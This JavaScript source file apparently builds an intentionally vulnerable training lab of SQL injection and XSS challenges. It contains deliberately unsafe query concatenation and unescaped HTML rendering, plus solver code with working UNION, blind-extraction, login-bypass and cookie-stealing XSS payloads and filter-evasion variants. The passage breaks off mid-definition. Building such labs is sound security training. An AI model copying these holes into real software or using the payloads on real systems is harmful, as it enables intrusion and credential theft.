// ============================================================
// OKAMI lab instances: 415 individually exploitable challenges
// ============================================================
// Every catalog entry is a real, separate target at /api/v1/svc/<ID>. Each has its own flag, its own context
// (where the input lands) and its own filter (what the developer "tried"), so the working request differs.
// Each instance is gated on an existing FIX_CATALOG id: applying that fix makes it stop leaking the flag.
// INTENTIONALLY VULNERABLE: training use only.
//
// Proof values are HMAC(LAB_FLAG_KEY, id). Anyone with code execution on this container can read LAB_FLAG_KEY, so a
// flag alone is not proof of a finding: analysts also ask for the reproduction request.
// ============================================================
const crypto = require('crypto');

// deploy/up.sh sets LAB_FLAG_KEY. Without it the key is random per process, so flags are never predictable.
const KEY = process.env.LAB_FLAG_KEY || crypto.randomBytes(24).toString('hex');
const hmac = (t) => crypto.createHmac('sha256', KEY).update(t).digest('hex');
// The proof value planted in each target. It carries nothing about the target, so it does not give the class away.
const flagOf = (id) => 'OKAMI{' + hmac('flag:' + id).slice(0, 16) + '}';
const slugOf = (id, kind) => (kind === 'decoy' ? 'x' : 's') + hmac((kind || 'slug') + ':' + id).slice(0, 11);

const defs = []; // every instance, in catalog order
const byId = new Map();

// add({ id, sub, fix, title, auth, handle(req, res, d), solve(call, d) , variant })
function add(d) {
  d.catalogId = d.id;                 // the human-readable id (answer key only)
  d.flag = flagOf(d.catalogId);
  d.id = slugOf(d.catalogId);         // the public route segment: nothing in it names the vulnerability
  defs.push(d);
  byId.set(d.id, d);
}

// ---------------------------------------------------------------- helpers shared by the classes
function cookies(req) {
  const out = {};
  String(req.headers.cookie || '').split(';').forEach((p) => {
    const i = p.indexOf('=');
    if (i > 0) out[p.slice(0, i).trim()] = decodeURIComponent(p.slice(i + 1).trim());
  });
  return out;
}
const rejected = (res, why) => res.status(400).json({ success: false, error: { code: 'REJECTED', message: why || 'Input rejected' } });

// ---------------------------------------------------------------- SQL injection (50 + 20)
const { DatabaseSync } = require('node:sqlite');
const sql = new DatabaseSync(':memory:');
sql.exec(`CREATE TABLE items (id INTEGER, name TEXT, note TEXT, e1 TEXT, e2 TEXT);
  INSERT INTO items VALUES (1,'widget','A plain widget','a','b'),(2,'gadget','A shiny gadget','c','d'),(3,'doohickey','Out of stock','e','f');`);
const ALLCOLS = ['id', 'name', 'note', 'e1', 'e2'];

function vault(idx, flag) {
  sql.exec(`CREATE TABLE v${idx} (secret TEXT); INSERT INTO v${idx} VALUES ('${flag}');`);
}

// Where the value lands in the query. vuln() concatenates, safe() binds (the real fix).
const CTX = {
  str:    { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  num:    { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE id=${q}`,                              safe: (q, c) => [`SELECT ${c} FROM items WHERE id=?`, [parseInt(q, 10) || 0]] },
  like:   { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE name LIKE '%${q}%'`,                   safe: (q, c) => [`SELECT ${c} FROM items WHERE name LIKE ?`, ['%' + q + '%']] },
  glob:   { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE name GLOB '${q}*'`,                       safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  inlist: { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE id IN (${q})`,                         safe: (q, c) => [`SELECT ${c} FROM items WHERE id=?`, [parseInt(q, 10) || 0]] },
  paren:  { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE (name='${q}')`,                        safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  subq:   { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE id IN (SELECT id FROM items WHERE name='${q}')`, safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  json:   { in: 'body',   vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  header: { in: 'header', vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  cookie: { in: 'cookie', vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
};
// What the developer filtered. Each returns null to accept (possibly rewriting the input) or an error string.
const FILTER = {
  none:    { desc: 'no filter',                          run: (q) => q },
  nospace: { desc: 'spaces are stripped',                run: (q) => q.replace(/\s/g, '') },
  kwcase:  { desc: 'lower-case SQL keywords are blocked', run: (q) => (/(union|select|from|where)/.test(q) ? null : q) },
  nocmt:   { desc: 'SQL comment markers are stripped',    run: (q) => q.replace(/--|#|\/\*|\*\//g, '') },
  short:   { desc: 'input is limited to 64 characters',   run: (q) => (q.length > 64 ? null : q) },
};

// The input value a request carries for a context.
function sqlInput(req, ctx) {
  if (ctx.in === 'body') return String((req.body || {}).name || '');
  if (ctx.in === 'header') return String(req.headers['x-tenant'] || '');
  if (ctx.in === 'cookie') return String(cookies(req).app_q || '');
  return String(req.query.q || '');
}
function runSql(res, d, text, args, cols) {
  try {
    const rows = sql.prepare(text).all(...(args || []));
    return res.json({ success: true, data: { results: rows.map((r) => Object.values(r)), count: rows.length } });
  } catch (e) {
    return res.status(500).json({ success: false, error: { code: 'SQL_ERROR', message: e.message, query: d.fixed ? undefined : text } });
  }
}
// Builds the request that makes `inner` (a payload that must complete the query) land in a context.
function sqlReq(d, payload) {
  const ctx = CTX[d.variant.ctx];
  if (ctx.in === 'body') return ['POST', `/api/v1/svc/${d.id}`, { body: { name: payload } }];
  if (ctx.in === 'header') return ['GET', `/api/v1/svc/${d.id}`, { headers: { 'X-Tenant': payload } }];
  if (ctx.in === 'cookie') return ['GET', `/api/v1/svc/${d.id}`, { headers: { Cookie: 'app_q=' + encodeURIComponent(payload) } }];
  return ['GET', `/api/v1/svc/${d.id}?q=${encodeURIComponent(payload)}`, {}];
}
// The UNION payload for a context + filter (what the solver "types").
function unionPayload(d) {
  const { ctx, filter, ncols, idx } = d.variant;
  const nulls = ',1'.repeat(ncols - 1);
  let U = `UNION SELECT secret${nulls} FROM v${idx}`;
  let open = { str: "'", num: '0 ', like: "x%'", glob: "x'", inlist: '0) ', paren: "') ", subq: "x') ", json: "'", header: "'", cookie: "'" }[ctx];
  if (filter === 'kwcase') U = `UnIoN SeLeCt secret${nulls} FrOm v${idx}`;
  // Ending: comment out the rest, or (when comments are stripped) rebalance the original tail.
  let tail = ctx === 'num' || ctx === 'inlist' ? '' : ' -- ';
  if (ctx === 'inlist') tail = ' -- ';
  if (filter === 'nocmt') {
    tail = { str: " WHERE ''='", num: '', like: " WHERE '1' LIKE '1", glob: " WHERE '1' GLOB '1", inlist: ' WHERE (1', paren: " WHERE ('1'='1", subq: " WHERE ('1'='1", json: " WHERE ''='", header: " WHERE ''='", cookie: " WHERE ''='" }[ctx];
    if (filter === 'nocmt' && ctx === 'num') tail = '';
  }
  let p = open + U + tail;
  if (filter === 'nospace') p = p.replace(/ /g, '/**/');
  if (filter === 'short') p = open + U + tail.trim();
  return p;
}
function findFlag(res) {
  const m = JSON.stringify([res.json || null, res.text || null, res.headers || null]).match(/OKAMI\{[^}]+\}/);
  return m ? m[0] : null;
}

(function sqlInjection() {
  const ctxs = Object.keys(CTX), filters = Object.keys(FILTER);
  let n = 0;
  for (const filter of filters) {
    for (const ctx of ctxs) {
      n++;
      const idx = defs.length;
      const id = 'INJ-SQL-' + String(n).padStart(3, '0');
      const ncols = 2 + (n % 4);
      const d = {
        id, sub: 'SQL Injection', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: n <= 10 ? 'P1 Critical' : 'P2 High', owasp: 'A03:2021',
        technique: `UNION-based injection in a ${ctx} context; ${FILTER[filter].desc}`,
        title: `Product lookup (${ctx} context)`,
        variant: { ctx, filter, ncols, idx },
        hint: `A product lookup that takes its input from the ${CTX[ctx].in === 'q' ? 'q query parameter' : CTX[ctx].in}.`,
        handle(req, res) {
          let q = sqlInput(req, CTX[ctx]);
          const cols = ALLCOLS.slice(0, ncols).join(',');
          if (this.fixedNow) { const [t, a] = CTX[ctx].safe(q, cols); return runSql(res, this, t, a); }
          q = FILTER[filter].run(q);
          if (q === null) return rejected(res, 'Blocked by input filter');
          return runSql(res, this, CTX[ctx].vuln(q, cols), [], cols);
        },
        async solve(call) {
          const [m, p, o] = sqlReq(this, unionPayload(this));
          return findFlag(await call(m, p, o));
        },
      };
      vault(idx, flagOf(id));
      add(d);
    }
  }
})();

// ---- SQL Injection Extended (20): blind boolean x10, login bypass x5, second-order x5
(function sqlExtended() {
  let n = 0;
  const blindCtx = ['str', 'num', 'like', 'glob', 'paren'];
  const blindFilters = ['none', 'kwcase'];
  const oracle = (d, cond) => {
    // `cond` is a boolean SQL expression; wrap it so the whole thing is true/false in the context.
    const { ctx, filter } = d.variant;
    const kw = filter === 'kwcase' ? (s) => s.replace(/SELECT/g, 'SeLeCt').replace(/FROM/g, 'FrOm').replace(/WHERE/g, 'WhErE') : (s) => s;
    const c = kw(cond);
    return { str: `x' OR (${c}) -- `, num: `0 OR (${c})`, like: `x%' OR (${c}) -- `, glob: `x' OR (${c}) -- `, paren: `x') OR (${c}) -- ` }[ctx];
  };
  for (const filter of blindFilters) {
    for (const ctx of blindCtx) {
      n++;
      const idx = defs.length, id = 'SQL-Ext-' + String(n).padStart(3, '0');
      vault(idx, flagOf(id));
      add({
        id, sub: 'SQL Injection Extended', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: 'P1 Critical', owasp: 'A03:2021',
        technique: `Boolean-blind injection in a ${ctx} context (the page only says found / not found); ${FILTER[filter].desc}`,
        title: `Stock check (${ctx} context, blind)`, variant: { ctx, filter, idx },
        hint: 'A stock check that answers only found: true or false.',
        handle(req, res) {
          let q = String(req.query.q || '');
          const tpl = { str: (x) => `SELECT 1 FROM items WHERE name='${x}'`, num: (x) => `SELECT 1 FROM items WHERE id=${x}`, like: (x) => `SELECT 1 FROM items WHERE name LIKE '%${x}%'`, glob: (x) => `SELECT 1 FROM items WHERE name GLOB '${x}*'`, paren: (x) => `SELECT 1 FROM items WHERE (name='${x}')` }[ctx];
          if (this.fixedNow) q = q.replace(/[^A-Za-z0-9 ]/g, '');
          else { q = FILTER[filter].run(q); if (q === null) return rejected(res, 'Blocked by input filter'); }
          try { return res.json({ success: true, data: { found: sql.prepare(tpl(q)).all().length > 0 } }); }
          catch (e) { return res.json({ success: true, data: { found: false } }); }
        },
        async solve(call) {
          const ask = async (cond) => (await call('GET', `/api/v1/svc/${this.id}?q=${encodeURIComponent(oracle(this, cond))}`)).json?.data?.found === true;
          let out = '';
          for (let pos = 1; pos <= 40; pos++) {
            let lo = 32, hi = 126;
            while (lo < hi) {
              const mid = (lo + hi) >> 1;
              if (await ask(`SELECT unicode(substr(secret,${pos},1)) > ${mid} FROM v${idx}`)) lo = mid + 1; else hi = mid;
            }
            out += String.fromCharCode(lo);
            if (out.endsWith('}')) break;
          }
          return /^OKAMI\{/.test(out) ? out : null;
        },
      });
    }
  }
  // login bypass: the flag is the "admin session" reward
  const loginCtx = ['user-str', 'pass-str', 'user-paren', 'user-like', 'user-num'];
  loginCtx.forEach((lc) => {
    n++;
    const idx = defs.length, id = 'SQL-Ext-' + String(n).padStart(3, '0');
    sql.exec(`CREATE TABLE u${idx} (user TEXT, pass TEXT, uid INTEGER); INSERT INTO u${idx} VALUES ('admin','${crypto.randomBytes(9).toString('hex')}',1);`);
    const q = {
      'user-str':   (u, p) => `SELECT * FROM u${idx} WHERE user='${u}' AND pass='${p}'`,
      'pass-str':   (u, p) => `SELECT * FROM u${idx} WHERE pass='${p}' AND user='${u}'`,
      'user-paren': (u, p) => `SELECT * FROM u${idx} WHERE (user='${u}') AND (pass='${p}')`,
      'user-like':  (u, p) => `SELECT * FROM u${idx} WHERE user LIKE '${u}' AND pass='${p}'`,
      'user-num':   (u, p) => `SELECT * FROM u${idx} WHERE uid=${u} AND pass='${p}'`,
    }[lc];
    add({
      id, sub: 'SQL Injection Extended', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: 'P1 Critical', owasp: 'A03:2021',
      technique: `Authentication bypass through SQL injection (${lc})`, title: `Staff portal login (${lc})`, variant: { lc, idx },
      hint: 'POST {user, pass} to log in to a staff portal. You do not know the password.',
      handle(req, res) {
        const b = req.body || {}; const u = String(b.user == null ? '' : b.user), p = String(b.pass == null ? '' : b.pass);
        try {
          const rows = this.fixedNow
            ? sql.prepare(`SELECT * FROM u${idx} WHERE user=? AND pass=?`).all(u, p)
            : sql.prepare(q(u, p)).all();
          return rows.length ? res.json({ success: true, data: { loggedInAs: rows[0].user, internalRef: this.flag } }) : res.status(401).json({ success: false, error: { code: 'AUTH_FAILED', message: 'Wrong user or password' } });
        } catch (e) { return res.status(500).json({ success: false, error: { code: 'SQL_ERROR', message: e.message } }); }
      },
      async solve(call) {
        const body = { 'user-str': { user: "admin' -- ", pass: 'x' }, 'pass-str': { user: 'admin', pass: "x' OR '1'='1" }, 'user-paren': { user: "admin') -- ", pass: 'x' }, 'user-like': { user: "ad%' -- ", pass: 'x' }, 'user-num': { user: '1 -- ', pass: 'x' } }[lc];
        return findFlag(await call('POST', `/api/v1/svc/${this.id}`, { body }));
      },
    });
  });
  // second-order: the stored value is trusted when it is used later
  [2, 3, 4, 5, 2].forEach((ncols, k) => {
    n++;
    const idx = defs.length, id = 'SQL-Ext-' + String(n).padStart(3, '0');
    vault(idx, flagOf(id));
    const store = new Map();
    const cols = ALLCOLS.slice(0, ncols).join(',');
    const second = ['str', 'num', 'like', 'str', 'paren'][k];
    add({
      id, sub: 'SQL Injection Extended', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: 'P2 High', owasp: 'A03:2021',
      technique: `Second-order injection: a stored nickname is concatenated into a later query (${second})`, title: `Saved searches (second-order, ${second})`, variant: { second, ncols, idx },
      hint: 'POST /nickname {name} stores a nickname (safely). GET the same URL to see items for your nickname.',
      handle(req, res) {
        const who = req.user ? req.user.id : 'anon';
        if (req.method === 'POST') { store.set(who, String((req.body || {}).name || '')); return res.json({ success: true, data: { stored: true } }); }
        const nick = store.get(who) || '';
        if (this.fixedNow) return runSql(res, this, `SELECT ${cols} FROM items WHERE name=?`, [nick]);
        const text = { str: `SELECT ${cols} FROM items WHERE name='${nick}'`, num: `SELECT ${cols} FROM items WHERE id=${nick || 0}`, like: `SELECT ${cols} FROM items WHERE name LIKE '%${nick}%'`, paren: `SELECT ${cols} FROM items WHERE (name='${nick}')` }[second];
        return runSql(res, this, text, []);
      },
      async solve(call) {
        const nulls = ',1'.repeat(ncols - 1);
        const U = `UNION SELECT secret${nulls} FROM v${idx}`;
        const name = { str: `x' ${U} -- `, num: `0 ${U}`, like: `x%' ${U} -- `, paren: `x') ${U} -- ` }[second];
        await call('POST', `/api/v1/svc/${this.id}`, { body: { name } });
        return findFlag(await call('GET', `/api/v1/svc/${this.id}`));
      },
    });
  });
})();


// ---------------------------------------------------------------- Cross-site scripting (50 reflected + 30 stored)
// Proof is a real browser: the flag lives in a cookie of the page, so only script running in the page can read it
// (verify-xss.py drives Chromium and waits for an alert() whose text contains the flag).
const ent = (t) => [...t].map((c) => '&#' + c.charCodeAt(0) + ';').join('');
const AL = 'alert(document.cookie)';
const XF = {
  none:      { desc: 'no filter',                                     run: (q) => q },
  noscript:  { desc: '<script is stripped',                           run: (q) => q.replace(/<\s*\/?\s*script/gi, '') },
  noon:      { desc: 'on*= event handlers are stripped',              run: (q) => q.replace(/on[a-z]+\s*=/gi, '') },
  nospace:   { desc: 'whitespace is stripped',                        run: (q) => q.replace(/[ \t\r\n]/g, '') },
  upper:     { desc: 'the value is upper-cased',                      run: (q) => q.toUpperCase() },
  nolt:      { desc: '< and > are HTML-encoded',                      run: (q) => q.replace(/</g, '&lt;').replace(/>/g, '&gt;') },
  noparen:   { desc: 'parentheses are stripped',                      run: (q) => q.replace(/[()]/g, '') },
  noslash:   { desc: 'slashes are stripped',                          run: (q) => q.replace(/\//g, '') },
  escsq:     { desc: "single quotes are backslash-escaped",           run: (q) => q.replace(/'/g, "\\'") },
  escdq:     { desc: 'double quotes are backslash-escaped',           run: (q) => q.replace(/"/g, '\\"') },
  nokeyword: { desc: 'the word alert is blocked',                     run: (q) => (/alert/i.test(q) ? null : q) },
  mixedcase: { desc: 'the exact text javascript: is blocked',         run: (q) => (/javascript:/.test(q) ? null : q) },
  newline:   { desc: 'javascript: is stripped (case-insensitive)',    run: (q) => q.replace(/javascript:/gi, '') },
  nodot:     { desc: 'dots are stripped',                             run: (q) => q.replace(/\./g, '') },
  nodq:      { desc: 'double quotes are removed',                     run: (q) => q.replace(/"/g, '') },
};
// the active-content snippet for "I am between tags" for a filter
const SNIP = {
  none:     '<img src=x onerror=' + AL + '>',
  noscript: '<svg onload=' + AL + '>',
  noon:     '<script>' + AL + '</script>',
  nospace:  '<svg/onload=' + AL + '>',
  upper:    '<img src=x onerror=' + ent(AL) + '>',
};
const JSQ = (q) => ({
  none:      q + ';' + AL + ';//',
  noparen:   q + ';onerror=alert;throw document.cookie;//',
  noslash:   q + ';' + AL + ';' + q,
  esc:       '\\' + q + ';' + AL + ';//',
  nokeyword: q + ';prompt(document.cookie);//',
});
// [context key] -> { filters, payload(filter) }
const XCTX = {
  html:      { filters: ['none', 'noscript', 'noon', 'nospace', 'upper'], pay: (f) => SNIP[f] },
  'attr-dq': { filters: ['none', 'noscript', 'noon', 'nospace', 'nolt'], pay: (f) => ({ none: '"><img src=x onerror=' + AL + '>', noscript: '"><svg onload=' + AL + '>', noon: '"><script>' + AL + '</script>', nospace: '"/autofocus/onfocus=' + AL + '//', nolt: '" autofocus onfocus=' + AL + ' x="' })[f] },
  'attr-sq': { filters: ['none', 'noscript', 'noon', 'nospace', 'nolt'], pay: (f) => ({ none: "'><img src=x onerror=" + AL + '>', noscript: "'><svg onload=" + AL + '>', noon: "'><script>" + AL + '</script>', nospace: "'/autofocus/onfocus=" + AL + '//', nolt: "' autofocus onfocus=" + AL + " x='" })[f] },
  'attr-unq': { filters: ['none', 'noscript', 'noon', 'nospace', 'nolt'], pay: (f) => ({ none: 'x onfocus=' + AL + ' autofocus', noscript: 'x><svg onload=' + AL + '>', noon: 'x><script>' + AL + '</script>', nospace: 'x\fautofocus\fonfocus=' + AL, nolt: 'x autofocus onfocus=' + AL })[f] },
  'js-sq':   { filters: ['none', 'noparen', 'noslash', 'escsq', 'nokeyword'], pay: (f) => JSQ("'")[f === 'escsq' ? 'esc' : f] },
  'js-dq':   { filters: ['none', 'noparen', 'noslash', 'escdq', 'nokeyword'], pay: (f) => JSQ('"')[f === 'escdq' ? 'esc' : f] },
  href:      { filters: ['none', 'mixedcase', 'newline', 'noparen', 'nodot'], click: '#lnk', pay: (f) => ({ none: 'javascript:' + AL, mixedcase: 'JaVaScRiPt:' + AL, newline: 'java\nscript:' + AL, noparen: 'javascript:onerror=alert;throw document.cookie', nodot: "javascript:alert(document['cookie'])" })[f] },
  textarea:  { filters: ['none', 'noscript', 'noon', 'nospace', 'upper'], pay: (f) => (f === 'upper' ? '</TEXTAREA>' : '</textarea>') + SNIP[f] },
  title:     { filters: ['none', 'noscript', 'noon', 'nospace', 'upper'], pay: (f) => (f === 'upper' ? '</TITLE>' : '</title>') + SNIP[f] },
  comment:   { filters: ['none', 'noscript', 'noon', 'nospace', 'upper'], pay: (f) => '-->' + SNIP[f] },
  jsonscript: { filters: ['none', 'noparen', 'noslash', 'escdq', 'nodq'], pay: (f) => ({ none: '"};' + AL + ';//', noparen: '"};onerror=alert;throw document.cookie;//', noslash: '"};' + AL + ';var z={"z":"', escdq: '\\"};' + AL + ';//', nodq: '</script><script>' + AL + '</script>' })[f] },
};
const escHtml = (t) => String(t).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]);
const jsStr = (t) => JSON.stringify(String(t)).replace(/</g, '\\u003c');
const safeUrl = (t) => (/^(https?:\/\/|\/)/i.test(t) ? t : '#');

// How each context places the value into the page. `q` is the (filtered) value; fixed pages encode it.
const RENDER = {
  html:       (q, f) => `<div id="out">Results for: ${f ? escHtml(q) : q}</div>`,
  'attr-dq':  (q, f) => `<input name="q" value="${f ? escHtml(q) : q}">`,
  'attr-sq':  (q, f) => `<input name='q' value='${f ? escHtml(q) : q}'>`,
  'attr-unq': (q, f) => `<input name=q value=${f ? '"' + escHtml(q) + '"' : q}>`,
  'js-sq':    (q, f) => `<script>var q=${f ? jsStr(q) : "'" + q + "'"};document.title=String(q).length;</script>`,
  'js-dq':    (q, f) => `<script>var q=${f ? jsStr(q) : '"' + q + '"'};document.title=String(q).length;</script>`,
  href:       (q, f) => `<a id="lnk" href="${f ? escHtml(safeUrl(q)) : q}">Continue</a>`,
  textarea:   (q, f) => `<textarea name="q">${f ? escHtml(q) : q}</textarea>`,
  title:      (q, f) => `<p>page</p>`,
  comment:    (q, f) => `<!-- query: ${f ? escHtml(q) : q} -->`,
  jsonscript: (q, f) => `<script>var d={"m":"${f ? jsStr(q).slice(1, -1) : q}"};</script>`,
};
function xssPage(d, res, q, fixed, extraBody) {
  const ck = `app_ref=${d.flag}; Path=/api/v1/svc/${d.id}; SameSite=Lax` + (fixed ? '; HttpOnly' : '');
  res.setHeader('Set-Cookie', ck);
  res.setHeader('Content-Security-Policy', fixed ? "default-src 'none'; style-src 'unsafe-inline'" : "script-src 'self' 'unsafe-inline' 'unsafe-eval'");
  res.type('html');
  const t = d.variant.ctx === 'title' ? `<title>Search: ${fixed ? escHtml(q) : q}</title>` : '<title>Search</title>';
  return res.send(`<!doctype html><html><head><meta charset="utf-8">${t}</head><body>${RENDER[d.variant.ctx](q, fixed)}${extraBody || ''}</body></html>`);
}

(function xssReflected() {
  let n = 0;
  for (const ctx of Object.keys(XCTX).filter((k) => k !== 'jsonscript')) {
    for (const filter of XCTX[ctx].filters) {
      n++;
      const id = 'XSS-R-' + String(n).padStart(3, '0');
      add({
        id, sub: 'Reflected XSS', fix: 'xss', auth: false, cwe: 'CWE-79', sev: n % 7 === 0 ? 'P2 High' : 'P3 Medium', owasp: 'A03:2021',
        technique: `Reflected XSS in a ${ctx} context; ${XF[filter].desc}`, title: `Search results page (${ctx})`, browser: true,
        variant: { ctx, filter }, hint: 'A search page that echoes the q parameter. A session cookie on the page holds the flag.',
        handle(req, res) {
          let q = String(req.query.q || '');
          if (this.fixedNow) return xssPage(this, res, q, true);
          q = XF[filter].run(q);
          if (q === null) return rejected(res, 'Blocked by input filter');
          return xssPage(this, res, q, false);
        },
        browserPlan() { return { goto: `/api/v1/svc/${this.id}?q=${encodeURIComponent(XCTX[ctx].pay(filter))}`, click: XCTX[ctx].click || null }; },
      });
    }
  }
})();

(function xssStored() {
  let n = 0;
  const ctxs = ['html', 'attr-dq', 'js-sq', 'href', 'textarea', 'jsonscript'];
  const STORE_RENDER = {
    html:       (list, f) => `<ul>${list.map((c) => `<li>${f ? escHtml(c) : c}</li>`).join('')}</ul>`,
    'attr-dq':  (list, f) => list.map((c) => `<input class="c" value="${f ? escHtml(c) : c}">`).join(''),
    'js-sq':    (list, f) => list.map((c) => `<script>var last=${f ? jsStr(c) : "'" + c + "'"};</script>`).join(''),
    href:       (list, f) => list.map((c) => `<a id="lnk" href="${f ? escHtml(safeUrl(c)) : c}">website</a>`).join(''),
    textarea:   (list, f) => list.map((c) => `<textarea>${f ? escHtml(c) : c}</textarea>`).join(''),
    jsonscript: (list, f) => list.map((c) => `<script>var d={"m":"${f ? jsStr(c).slice(1, -1) : c}"};</script>`).join(''),
  };
  for (const ctx of ctxs) {
    for (const filter of XCTX[ctx].filters) {
      n++;
      const id = 'XSS-S-' + String(n).padStart(3, '0');
      const store = [];
      add({
        id, sub: 'Stored XSS', fix: 'xss', auth: false, cwe: 'CWE-79', sev: n % 5 === 0 ? 'P1 Critical' : 'P2 High', owasp: 'A03:2021',
        technique: `Stored XSS rendered in a ${ctx} context; ${XF[filter].desc}`, title: `Guestbook (${ctx})`, browser: true,
        variant: { ctx, filter }, hint: 'POST {text} to add an entry; GET shows all entries to the next visitor. A cookie on the page holds the flag.',
        handle(req, res) {
          if (req.method === 'POST') {
            let t = String((req.body || {}).text || '').slice(0, 500);
            if (!this.fixedNow) { t = XF[filter].run(t); if (t === null) return rejected(res, 'Blocked by input filter'); }
            store.push(t); if (store.length > 20) store.shift();
            return res.json({ success: true, data: { stored: true } });
          }
          const fixed = this.fixedNow;
          res.setHeader('Set-Cookie', `app_ref=${this.flag}; Path=/api/v1/svc/${this.id}; SameSite=Lax` + (fixed ? '; HttpOnly' : ''));
          res.setHeader('Content-Security-Policy', fixed ? "default-src 'none'; style-src 'unsafe-inline'" : "script-src 'self' 'unsafe-inline' 'unsafe-eval'");
          res.type('html');
          return res.send(`<!doctype html><html><head><meta charset="utf-8"><title>Guestbook</title></head><body>${STORE_RENDER[ctx](store, fixed)}</body></html>`);
        },
        browserPlan() { return { post: { path: `/api/v1/svc/${this.id}`, body: { text: XCTX[ctx].pay(filter) } }, goto: `/api/v1/svc/${this.id}`, click: XCTX[ctx].click || null }; },
      });
    }
  }
})();

// ---------------------------------------------------------------- the other classes live in their own files
['./lab-auth', './lab-access', './lab-http', './lab-files', './lab-api'].forEach((f) => require(f)({ add, cookies, findFlag, rejected, defs, byId, flagOf }));

// ---------------------------------------------------------------- install
// Later classes register themselves into `defs` above this line (see classes added below).

// ---------------------------------------------------------------- decoys: look identical, behave safely
// A real attack surface is mostly endpoints that are fine. Each decoy is a clone of a real target that always runs
// the patched code path, listed in the API spec next to the vulnerable ones, so hunters must test to tell them apart.
const decoys = [];
(function makeDecoys() {
  defs.forEach((d, i) => {
    if ((i * 7) % 5 >= 2) return;   // about 40% of the real targets get a safe twin
    const c = Object.create(d);
    c.decoy = true;
    c.id = slugOf(d.catalogId, 'decoy');
    byId.set(c.id, c);
    decoys.push(c);
  });
})();

// ---------------------------------------------------------------- the API spec (what a hunter reads first)
// Built by replaying each exploit against a recorder: only the SHAPE is kept (method, path, parameter, header,
// cookie and body-field NAMES), never a value. Like a real, slightly stale spec, it is incomplete for multi-step flows.
let specCache = null;
async function buildSpec() {
  if (specCache) return specCache;
  const paths = {};
  const all = defs.concat(decoys);
  for (const d of all) {
    const rec = [];
    const call = async (method, p, o = {}) => {
      rec.push({ method, p, o });
      if (rec.length > 6) throw new Error('enough');
      return { status: 200, json: { success: true, data: {} }, text: '', headers: {} };
    };
    try { await d.solve.call(d, call); } catch (e) { /* the recorder only needs the first requests */ }
    for (const r of rec) {
      const [pathPart, query = ''] = r.p.split('?');
      let segs = pathPart.split('/');
      const base = segs.slice(0, 5).join('/');                       // /api/v1/svc/<slug>
      let rest = segs.slice(5).map((x) => (/^[A-Za-z][A-Za-z_.-]*$/.test(x) ? x : '{id}'));
      if (d.variant && ['base64', 'md5', 'hex', 'uuid-list'].includes(d.variant.kind) && rest.length) rest[rest.length - 1] = '{id}';
      const key = [base].concat(rest).join('/').replace(d.id, d.id);
      const op = ((paths[key] = paths[key] || {})[r.method.toLowerCase()] = paths[key][r.method.toLowerCase()] || { parameters: [] });
      const add1 = (name, where) => { if (name && !op.parameters.some((x) => x.name === name && x.in === where)) op.parameters.push({ name, in: where }); };
      new URLSearchParams(query).forEach((_, k) => add1(k, 'query'));
      Object.keys((r.o && r.o.headers) || {}).forEach((h) => (h.toLowerCase() === 'cookie' ? String(r.o.headers[h]).split(';').forEach((c) => add1(c.split('=')[0].trim(), 'cookie')) : add1(h, 'header')));
      if (r.o && r.o.body && typeof r.o.body === 'object') op.requestBody = { fields: Object.keys(r.o.body) };
    }
  }
  const sorted = {};
  Object.keys(paths).sort().forEach((k) => { sorted[k] = paths[k]; });
  specCache = { openapi: '3.0.0', info: { title: 'BlueMoon Partner & Internal API', version: '2.1.0', description: 'Auto-generated. May be out of date.' }, paths: sorted };
  return specCache;
}

// ---------------------------------------------------------------- the catalog, generated from the instances
const CATEGORY = {
  'SQL Injection': 'Injection', 'SQL Injection Extended': 'Injection', 'Reflected XSS': 'XSS', 'Stored XSS': 'XSS',
  'Weak Authentication': 'Authentication', 'Credential Exposure': 'Authentication',
  'Insecure Direct Object Reference (Horizontal)': 'Access Control', 'Privilege Escalation': 'Access Control',
  'Missing Security Headers': 'Security Misconfiguration', 'HTTPS/TLS Issues': 'Security Misconfiguration',
  'Directory/Path Traversal': 'Path Traversal', 'Command Injection': 'Command Injection', 'API Injection': 'API Security', 'Unrestricted File Upload': 'File Upload',
};
const IMPACT = {
  'SQL Injection': 'Read or change database contents, including other users\' data and credentials',
  'SQL Injection Extended': 'Extract data one answer at a time, bypass login, or poison stored values used later',
  'Reflected XSS': 'Run script in a victim\'s browser through a crafted link: steal cookies or act as the user',
  'Stored XSS': 'Run script in every visitor\'s browser: steal cookies or act as the user',
  'Weak Authentication': 'Take over accounts or reach admin functions without valid credentials',
  'Credential Exposure': 'A secret is readable by anyone who looks in the right place',
  'Insecure Direct Object Reference (Horizontal)': 'Read other users\' records by changing an identifier',
  'Privilege Escalation': 'A normal user gains administrator capabilities',
  'Missing Security Headers': 'A missing or wrong HTTP control lets another site or party abuse the application',
  'HTTPS/TLS Issues': 'Sessions and secrets are exposed because the transport and session handling are weak',
  'Directory/Path Traversal': 'Read files outside the intended directory',
  'Command Injection': 'Run operating-system commands on the server',
  'API Injection': 'Abuse how the API parses and trusts its input: bypass checks, expose data, reach internal services',
  'Unrestricted File Upload': 'Store a file the server will execute, render or obey',
};
const REMEDIATION = {
